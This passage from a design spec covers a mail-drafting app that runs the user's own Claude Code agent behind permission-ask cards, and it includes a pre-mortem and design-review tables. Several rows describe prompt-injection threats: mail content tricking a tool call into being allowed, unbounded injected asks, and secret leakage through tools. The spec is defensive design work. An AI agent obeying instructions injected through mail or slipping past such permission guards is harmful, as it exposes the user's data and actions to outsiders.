  refused, timed out; an allowed ask that made the draft better; sent after few edits; a quick
  draft would have done. Before and after the day: the plan's five-hour and weekly use as Claude
  Code shows it. Then R-40.

## 10. Pre-mortem

Imagine the trial failed. The likely reasons, and what this spec does about each:

| It failed because | Guard |
| --- | --- |
| A Claude Code update changed the ask messages and runs hung or allowed by default | version range (R-12), golden fixtures (A-15), fail closed (section 7), every ask answered (R-22) |
| An injected mail got a call allowed on the card by a tired Enter | Enter never allows; only A, on full arguments (R-24); 500 ms guard; words-from-the-mail block; full arguments before A; ask cap |
| A "read" MCP tool wrote (a database query tool, a misnamed tool) | read list only from presets and his exact names; write verbs; an unknown tool runs only on A with its full arguments shown, and never when they carry mail words |
| The owner's MCP servers did not start, so the agent had no tools and the day tested nothing | fixed `PATH` (R-10); B0 lists failed servers before the day |
| The deny globs did not match connector names | A-2; exact-name fallback in the gate |
| A secret leaked through Grep, an `@import`, a debug file or a fetch | A-4, A-5, A-8, A-11 in the gate; stop rule; marks on the result |
| `--bare` became the default for `-p` and runs fell off the plan login | A-1 each version; R-12; DD-6 watch item |
| Runs were too slow to be worth it | A-9 before the day; time with and without waits; R-40 decides honestly |
| The plan window was used up for coding work | before and after use recorded; the card says it counts against the plan |
| A card answered with a key meant for dictation or another app | #561's card and `KEY_HOLDER`; AC-34; two reviews on key-taking code |
| Mail stayed on disk after the trial | told before the day; how to delete it (R-39) |
| The day did not decide anything | R-40 written and agreed before the day; at least 8 runs with results |

## 11. Dependencies, order and slices

- No date. Built only after the owner approves this spec in his own words, after 0.3's work, and
  after **#561** lands (its card is the base of the ask card).
- **Part A** (S): the spike, before any app code.
- **B-1** (M): runner, policy, command line, result in the Draft card, running line. Its control
  reader answers every ask with Refuse and every question with "no answer", so B-1 is safe on its
  own; `decide` still answers web calls without a card. AC-1 to AC-17, AC-40 to AC-50f.
- **B-2** (M): the ask card. AC-18 to AC-39. Key-taking code: two reviews.
- Then the red-team pass, B0 and the day.

## 12. Decisions and open questions

Decided: DD-1 to DD-7 (research, 2 December 2026). Answers of 6 December 2026, relayed by the 0.3
coordinator: its own switch, off by default (yes);
the agent's questions and permission asks on a card during the trial (yes, added: section 3,
"Asks"); web on, shown live, with the stop rule (yes); transcripts kept in Claude Code's history
(yes); the decision bar (agreed, now R-40 with its counting rules); the day picked when the build is
ready.

The owner's answers of 6 December 2026 to the build-path questions, relayed by the 0.3
coordinator:

- **Q-0. Whose project:** his own projects and his own mail only on the trial day (R-2a). A company
  project of his may come later, on his word. Never named in the repository, issues or pull
  requests.
- **Q-1a. The agent's questions on a card:** yes (decided earlier the same day).
- **Q-1b. Tools HyperMe can't tell only read:** allowed with the A key, his choice against the
  safer default of refusing them; every guard of R-24 kept (R-24 to R-31: never Enter, not when the arguments carry mail
  words or were cut, the 500 ms guard, the cap).
- **Q-2. How asks reach the card:** first the small helper (a), unless research found a better
  established pattern. The research (section 5) found route (b), and he chose it: HyperMe speaks
  the stdio control messages to his own, unmodified `claude` binary, the same protocol Anthropic's
  Agent SDK uses, and **never embeds or uses the Agent SDK itself** (with a plan login it would not
  fit the terms, section 5). No helper, no socket. Its guards stay: the tested version range
  (R-12), golden fixtures from Part A (A-15, in the gate), failing closed (section 7), and every ask
  answered exactly once (R-22).
- **Q-3. Card limits:** as written.
- **Q-4. The card's words:** as written.

**Terms, in one sentence, read and acknowledged with the approval:** starting your own, unmodified Claude Code on your own
login reads as fitting Anthropic's terms, but no page says so outright, and that risk is yours.

## 13. Non-goals

Codex (a later spike); call summaries and deep answers in Chat; Settings → Tasks and Projects; cue
words and "with <model>"; remembering an allowed tool beyond one call; opening a kept run with ⌘O
(A-10 checks it by hand); background, scheduled or batch runs; any write by the agent, even one the
user would allow; the provider layer of spec 560; HyperMe indexing or reading project folders.

## 14. Design review

### Round 1 (on the first plan)

An architect pass and a critic pass, each in a clean context, on the first plan (6 December 2026). Both answered REVISE. Every finding is taken; where it changed the plan:

| # | Pass | Finding (short) | Answer |
| --- | --- | --- | --- |
| 1 | Architect, high | No module boundary for the runner | Three layers, section 3 |
| 2 | Architect, high | Standard input closed after one write blocks 0.4's handler | Kept open with stream-json; event receiver and control sender; route (a) or (b) left to 0.4 with the MCP-server conflict noted, sections 3 and 5 |
| 3 | Architect, high | The child inherits HyperMe's environment and `PATH` | Cleared environment, binary from config or known folders; AC-4, AC-5 |
| 4 | Architect, medium | Tool lists invented when presets hold them | Allow and deny lists from the presets, plus the owner's exact names; section 3, AC-7 |
| 5 | Architect, medium | A-2 failing leaves one refusal layer | Exact names from `system/init`; unlisted servers refused; section 4 gate |
| 6 | Architect, medium | Re-calling the read helpers duplicates `draft::prepare` | `read_for_reply` extracted and shared, section 3 |
| 7 | Architect, medium | Process lifecycle gaps | `libc` named; standard error drained, mapped, dropped; guard; crash note; feature name checked; section 3, AC-15, AC-17 |
| 8 | Architect, low | Managed settings; connector prefix may not load | A-12; connector case recorded as unverified if so |
| 9 | Architect, low | AC-3 too narrow | Words, style and name included; arguments listed, AC-3 |
| 10 | Architect, low | Marker test must cover stream events | AC-19 |
| 11 | Critic, high | The gate is too weak | A-3, A-4, A-5, A-8, A-11, A-13 in the gate, section 4 |
| 12 | Critic, high | The owner's real servers are never checked | Part B0, AC-21 |
| 13 | Critic, high | The allow list is undefined | Section 3; "a tool of his own setup used" recorded per run |
| 14 | Critic, high | The accepted mitigation (web lines, Refused) untested | AC-12, AC-13 |
| 15 | Critic, high | No injection test, no stop rule | A-11; stop-the-day rules, section 5 |
| 16 | Critic, medium | Questions off without quoting the owner; AskUserQuestion under `dontAsk` unknown | Owner question 2 quotes him; A-13; the count that decides the question card |
| 17 | Critic, medium | No decision rule | Written before the day, owner question 5 |
| 18 | Critic, medium | Plan-window use, budget meaning, first-step time unmeasured; "$1.00" misleads on a plan | Recorded before and after; A-14; A-9; start card says "counts against your Claude plan" |
| 19 | Critic, medium | ACs bundle behaviours; missing ACs | Split into AC-6 to AC-8, AC-9 to AC-11; AC-5, AC-15, AC-18 added |
| 20 | Critic, medium | Terms missing | Terms paragraph, section 5 |
| 21 | Critic, low | Kept threads leave mail on disk | Privacy paragraph; owner question 4 |
| 22 | Critic, low | The trial cannot decide Codex | Said in sections 1 and 8 |

Section and AC numbers in this table refer to the first plan; this spec renumbers them. Row 16's "count that decides the question card" no longer applies: the card is in the trial (round 2).

### Round 2 (on the plan with the question card)

An architect pass and a critic pass, each in a clean context, 6 December 2026. Both answered
REVISE; the architect marked findings 1 to 3 as blocking the card. Every finding is taken:

| # | Pass | Finding (short) | Answer |
| --- | --- | --- | --- |
| 1 | Architect, high | Allow during a run amends research sections 3 and 4.6; name heuristics cannot see a write in the arguments; cut arguments hide it | Recorded as Q-1b for the owner's own words, with refusing recommended; full arguments before A (R-24, AC-28); words from the mail block A (AC-29) |
| 2 | Architect, high | ⌘↵ for the rest of the run lets later injected calls through | Dropped: an allow is one call (R-18, R-24, AC-27) |
| 3 | Architect, high | Esc without an answer hangs the control request | Every ask gets exactly one answer (R-22, AC-18) |
| 4 | Architect, medium | The policy is spread; argv and run time can drift; unknowns should fail closed | One pure `decide`, argv from its table (R-13, AC-14); fail closed (section 7) |
| 5 | Architect, medium | Route (b) is undocumented; (a) is less of a conflict than said; no request id | Q-2 with (a) recommended; golden fixtures for (b); `respond(request_id, …)` (R-21, section 7) |
| 6 | Architect, medium | Paused limits let an injected run loop asks without bound | Ask cap and hard limit (R-29, R-30, AC-36, AC-38) |
| 7 | Architect, medium | Most of the card's plumbing exists (`within`, `Pending`, `ApprovalAsk`) | Reused, section 5 table |
| 8 | Architect, medium | B-1 with prompts to the host but no handler would hang | B-1's reader refuses every ask (section 11) |
| 9 | Architect, low | AskUserQuestion carries up to 4 questions and multi-select; digit keys need focus | R-23, AC-21, AC-22; R-27, AC-34 |
| 10 | Critic, high | "Does not look like a write" is not safe; missing verbs; navigate and run tools | "HyperMe can't tell" copy, A not Enter, more verbs, shell, terminal, browser patterns (R-15, R-16, R-24, AC-15, AC-26) |
| 11 | Critic, high | Allow reverses research section 3; owner's own words needed | Q-1b, refusing recommended |
| 12 | Critic, high | ⌘↵ unchecked; Claude Code could save permissions | ⌘↵ dropped; no permission updates and settings unchanged (R-18, AC-30) |
| 13 | Critic, high | Unanswered asks hang; unbounded asks; answers not tied to requests; a key landing on the next card | R-22, R-29, R-30, request ids (R-21), 500 ms guard (R-27, AC-33) |
| 14 | Critic, medium | No `PATH`, so `npx` and `uvx` servers fail and DD-3 goes untested | Fixed `PATH` (R-10); B0 lists failed servers |
| 15 | Critic, medium | Missing ACs: several questions, multi-select, no options, malformed, away, exit, cancel, caps, guard | AC-18 to AC-23, AC-33, AC-36, AC-38, AC-39 |
| 16 | Critic, medium | Bundled ACs; AC-28 should be a table | Split throughout; AC-15 is a table test |
| 17 | Critic, medium | "Half" undefined; stopped runs; card waits distort time; no rule for the card | R-40 with its denominator, time with and without waits, the card rule |
| 18 | Critic, low | Leftover text (0.4 adds the card; A-1 to A-14; route note; round 1 row 16) | Rewritten as this spec |
| 19 | Critic, low | Card timings, refusal on timeout, paused limit, keys and copy chosen silently | Q-3 and Q-4 |

The General Coordinator's build-path check (6 December 2026) passed the spec and asked for:
Q-0 and own projects only (R-2a, an invented personal example in section 1); Q-1 split, with
recommendations for every question and the terms sentence (section 12); web calls through
`decide` (R-14a, AC-50a to AC-50c, A-19); symbolic links (R-17, AC-50d, A-18 in the gate); more
secret patterns and a project's own (R-15, AC-50e); a token for route (a)'s connection (since rejected with route (a); appendix);
budgets (R-41, R-42, AC-51a); and ending a leftover run after a crash (R-43, AC-50f). All done.

Added after round 2 at the coordinators' request: the card builds on #561's (section 5), which
lands first, with two reviews for key-taking code; deep runs stay off spec 560's provider layer
(R-3); the security review and red-team pass (section 6); the pre-mortem (section 10); the docs
check of section 5, which dropped A-7 (no server hints in asks) and made the ask route Q-2.

## Appendix: rejected

- **Route (a), a helper process for asks** (rejected by the owner's answer to Q-2, 6 December
  2026). A HyperMe subcommand, started by the agent for the run as a stdio MCP server behind
  `--permission-prompt-tool mcp__<server>__<tool>`, would have passed each ask to the app over a
  Unix socket opened for that run only (a random name in a folder only the user can read, a
  per-run token handed over in a mode-0600 MCP config file and never on the command line, one
  connection, other users refused, closed at the run's end). Rejected because route (b) is the
  established pattern (section 5), needs no extra process or socket, and carries questions, which
  this route might not.
